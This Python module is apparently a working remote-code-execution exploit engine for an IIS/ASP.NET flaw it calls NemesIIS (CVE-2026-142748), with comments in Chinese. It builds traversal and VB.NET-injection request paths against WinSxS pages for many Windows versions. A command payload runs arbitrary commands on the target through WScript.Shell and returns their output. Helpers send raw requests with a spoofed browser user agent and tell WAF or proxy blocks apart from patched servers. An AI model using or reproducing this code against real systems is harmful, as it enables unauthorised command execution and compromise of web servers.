# -*- coding: utf-8 -*-
"""
NemesIIS (CVE-2026-142748) 请求构造与原始收发引擎

技术要点（依据 Searchlight Cyber / VulnCheck 公开分析）：
  1) 旧版路径处理把 3 个以上点号视为上级目录，且 ASP.NET 的
     IsSuspiciousPhysicalPath 在路径 >259 字符时退化为弱检查（只看 "\\..\\"）；
  2) 无 Cookie 会话令牌 /(X(...))/ 后紧跟 /..? 时，aspnet_filter.dll 的
     savedQuery 指针未随 dst 回退而更新，导致查询串的一段被当作路径，
     从而把冒号和任意长的路径塞过 HTTP.sys 校验；
  3) VBCodeGenerator 把页面物理路径原样写进 #ExternalSource("...",1)，
     文件名里的弯引号（“ ”）和 U+2028 行分隔符可闭合字符串并注入 VB.NET，
     注入代码放在 Shared Sub New 中，在 ASP.NET 抛路径异常之前执行。
"""

import re
import socket
import ssl
import uuid
from urllib.parse import urlsplit

LS = "%E2%80%A8"          # U+2028 LINE SEPARATOR
LQ = "%E2%80%9C"          # U+201C 左弯引号
RQ = "%E2%80%9D"          # U+201D 右弯引号

_ENCODE_MAP = {
    "\u201c": LQ,
    "\u201d": RQ,
    "\u2028": LS,
    " ": "%20",
    "#": "%23",
    "&": "%26",
    "%": "%25",
}

# WinSxS 中 aspnet_webadmin 的 default.aspx（无语言指令的压缩 ASPX，按 VB.NET 编译）
WINSXS_DIRS = (
    # x86：Server 2019 / 2016 内置 .NET Framework（官方评估介质实测）
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22",
    # Server 2022 内置 4.8
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
    # Server 2025 内置 4.8.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3",
    # Windows 11 内置 4.8.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
    # Win10 / Server 2016+ 离线安装包
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.551_none_e43af837be6f8353",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6",
    # Win8.1 / Server 2012 R2 离线安装包
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3",
    # Win8 / Server 2012 离线安装包
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee",
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f",
    # amd64
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_b50de10ff887351c",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a412720117039d",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d724a3f25ca75",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9f8a03f27cbe",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_9c8db9a4a9f36602",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_145a37d52c8d6cc5",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_0d13972d879bc28a",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_6ce2ccfb28865649",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_1eac954140ba2ec0",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_daf8cb919299ee7a",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_d9ea727b938d4397",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_d589038f9a88fb49",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_d12d0a73a17fad6c",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_d01e399fa2734fbd",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_ba3d967f176c89f6",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_b92f3d69185fdf13",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_b4cdce7d1f5b96c5",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_b071d561265248e8",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_af63048d2745eb39",
    # ARM64
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d71a83f25cbb9",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a411d0011704e1",
    "arm64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_a7bb9ee803f27e02",
)


def vb_encode(text):
    """把一段 VB.NET 源码转成可放进 URL 路径的百分号编码片段。

    只编码必须编码的字符，其余（冒号、逗号、括号、单引号、等号）保持原样，
    与 Searchlight 原始 PoC 的请求形态一致。
    """
    out = []
    for ch in text:
        out.append(_ENCODE_MAP.get(ch, ch))
    return "".join(out)


def _wrap(lines):
    """拼接注入片段：以 :”,1) 闭合 #ExternalSource，末尾用单引号注释掉残余代码。"""
    body = [":\u201d,1)"] + list(lines) + ["'"]
    return vb_encode("\u2028".join(body))


def _vb_str(text):
    """把任意命令文本转成 VB.NET 字符串表达式。

    路径分隔符与引号不能直接出现在 URL 路径里（会被当成目录结构），
    因此统一用 Chr(n) 拼接，最终在目标端仍还原成原始命令行。
    例：dir C:\\Windows  ->  “dir C:” & Chr(92) & “Windows”
    """
    parts, buf = [], []
    for ch in text:
        if ch in "/\\\"":
            if buf:
                parts.append("\u201c%s\u201d" % "".join(buf))
                buf = []
            parts.append("Chr(%d)" % ord(ch))
        else:
            buf.append(ch)
    if buf:
        parts.append("\u201c%s\u201d" % "".join(buf))
    return " & ".join(parts) if parts else "\u201c\u201d"


def marker_body(nonce):
    """无害验证载荷：只写标记与主机名，不执行任何系统命令。"""
    return _wrap([
        "#If P=0",
        "End Sub",
        "Shared Sub New",
        "Dim r=HttpContext.Current.Response",
        "r.Write(\u201cNEMESIIS-R\u201d)",
        "r.Write(\u201cCE:\u201d)",
        "r.Write(System.Environment.MachineName)",
        "r.Headers(\u201cX-NemesiIS\u201d)=\u201c%s\u201d" % nonce,
        "r.Flush",
        "r.End",
        "End Sub",
        "Sub R(__ctrl)",
        "#Const P=1",
        "#EndIf",
    ])


def command_body(cmd, nonce):
    """命令执行载荷：在目标上执行任意命令，回显原始输出（保留换行）。

    统一用 cmd /c 包一层，这样管道、重定向、内置命令（dir/type/set）在
    真实目标的 WScript.Shell.Exec 下也能正常工作。
    """
    return _wrap([
        "#If P=0",
        "End Sub",
        "Shared Sub New",
        "Dim r=HttpContext.Current.Response",
        "Dim x=CreateObject(\u201cWScript.Shell\u201d).Exec(%s).StdOut.ReadAll"
        % _vb_str("cmd /c " + cmd),
        "r.Write(\u201cNEMESIIS-CMD:\u201d)",
        "r.Write(x)",
        "r.Headers(\u201cX-Nemesis-Out\u201d)=Convert.ToBase64String(System.Text.Encoding.UTF8.GetBytes(x))",
        "r.Headers(\u201cX-NemesiIS\u201d)=\u201c%s\u201d" % nonce,
        "r.Flush",
        "r.End",
        "End Sub",
        "Sub R(__ctrl)",
        "#Const P=1",
        "#EndIf",
    ])


def build_path(winsxs_dir, body):
    """组装完整请求路径：无 Cookie 令牌 + 注入片段 + 8 级三点回溯 + WinSxS 页。"""
    return (
        "/(X(A))/" + body
        + "/..." * 8 + "/Windows/WinSxS/" + winsxs_dir
        + "/default.aspx/" + "s" * 42 + "/..?" + "\\.." * 14 + "?x"
    )


def build_request(target, path, host_header=None, user_agent=None):
    """构造原始 HTTP 请求（不经过任何客户端规范化）。"""
    parts = urlsplit(target if "://" in target else "http://" + target)
    if parts.scheme not in ("http", "https") or not parts.hostname:
        raise ValueError("目标必须是 http(s) URL")
    tls = parts.scheme == "https"
    host = host_header or parts.netloc
    ua = user_agent or ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                        "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
    raw = (
        "GET " + path + " HTTP/1.1\r\n"
        "Host: " + host + "\r\n"
        "User-Agent: " + ua + "\r\n"
        "Accept: */*\r\n"
        "Accept-Encoding: identity\r\n"
        "Connection: close\r\n"
        "\r\n"
    ).encode("ascii")
    port = parts.port or (443 if tls else 80)
    return parts.hostname, port, tls, raw


def send_raw(host, port, tls, request, timeout=10.0, verify_tls=False):
    """向目标发送原始请求并读取完整响应字节。"""
    sock = socket.create_connection((host, port), timeout=timeout)
    try:
        if tls:
            ctx = ssl.create_default_context()
            if not verify_tls:
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
            sock = ctx.wrap_socket(sock, server_hostname=host)
        sock.settimeout(timeout)
        sock.sendall(request)
        chunks = []
        while True:
            try:
                chunk = sock.recv(65536)
            except socket.timeout:
                break
            if not chunk:
                break
            chunks.append(chunk)
        return b"".join(chunks)
    finally:
        try:
            sock.close()
        except Exception:
            pass


def dechunk(body):
    out, rest = b"", body
    while rest:
        line, _, rest = rest.partition(b"\r\n")
        try:
            size = int(line.split(b";", 1)[0], 16)
        except ValueError:
            return body
        if size == 0:
            return out
        out += rest[:size]
        rest = rest[size + 2:]
    return out


def parse_response(raw):
    """拆分状态行、响应头、响应体。"""
    head, _, body = raw.partition(b"\r\n\r\n")
    lines = head.split(b"\r\n") if head else []
    status_line = lines[0].decode("latin-1") if lines else ""
    headers = []
    for line in lines[1:]:
        text = line.decode("latin-1")
        if ":" in text:
            k, v = text.split(":", 1)
            headers.append((k.strip(), v.strip()))
    if b"transfer-encoding: chunked" in head.lower():
        body = dechunk(body)
    code = 0
    m = re.match(r"HTTP/\d\.\d\s+(\d{3})", status_line)
    if m:
        code = int(m.group(1))
    return {
        "status_line": status_line,
        "code": code,
        "headers": headers,
        "body": body,
        "raw": raw,
    }


def header_value(resp, name):
    for k, v in resp["headers"]:
        if k.lower() == name.lower():
            return v
    return None


def who_sent_400(body):
    """解读 400 响应由谁发出，用于区分 http.sys、IIS、WAF。"""
    if b"Invalid URL" in body:
        return "http.sys 直接拒绝（URL 对其不合法）"
    if len(body) <= 16 and b"Bad Request" in body:
        return "IIS 裸 400，与已打补丁版本的表现一致"
    if b"maxUrlLength" in body:
        return "ASP.NET 因 URL 长度在编译前拒绝，该站点未缩短路径，本 PoC 无法触达页面"
    if b"potentially dangerous Request.Path" in body:
        return "ASP.NET 在编译前判定路径含非法字符"
    if b"Runtime Error" in body:
        return "ASP.NET 应用模块在该 URL 上失败"
    low = body.lower()
    if b"nginx" in low or b"tengine" in low:
        return "IIS 前面的反向代理（nginx/tengine）返回"
    if not body:
        return "空响应体，通常由云 WAF/CDN 在回源前拦截"
    return None


def short_component(name):
    """把 WinSxS 组件名压缩成便于阅读的形式，如 x86 4.0.15920.100。"""
    parts = name.split("_")
    arch = parts[0] if parts else name
    version = "-"
    for piece in parts:
        if re.fullmatch(r"\d+\.\d+\.\d+(?:\.\d+)?", piece):
            version = piece
            break
    return "%s %s" % (arch, version)


def new_nonce():
    return uuid.uuid4().hex[:8]


def marker_hit(resp, nonce):
    """判断响应中是否出现代码执行标记。"""
    body = resp["body"]
    m = re.search(rb"NEMESIIS-RCE:([^\s<>&\"']{1,63})", body)
    if m:
        return "body", "NEMESIIS-RCE:" + m.group(1).decode("latin-1", "ignore")
    val = header_value(resp, "X-NemesiIS")
    if val and val.strip().lower() == nonce.lower():
        return "header", "X-NemesiIS: " + val.strip()
    return None, None


def command_output(resp):
    """提取命令回显：优先响应体（保留换行），其次 Base64 响应头。"""
    import base64
    body = resp["body"]
    m = re.search(rb"NEMESIIS-CMD:([\s\S]*?)(?:<html|<!DOCTYPE|</|$)", body)
    if m:
        return m.group(1).decode("utf-8", "ignore").strip("\r\n ")
    raw = header_value(resp, "X-Nemesis-Out")
    if raw:
        try:
            return base64.b64decode(raw + "===").decode("utf-8", "ignore").strip()
        except Exception:
            return raw
    return None
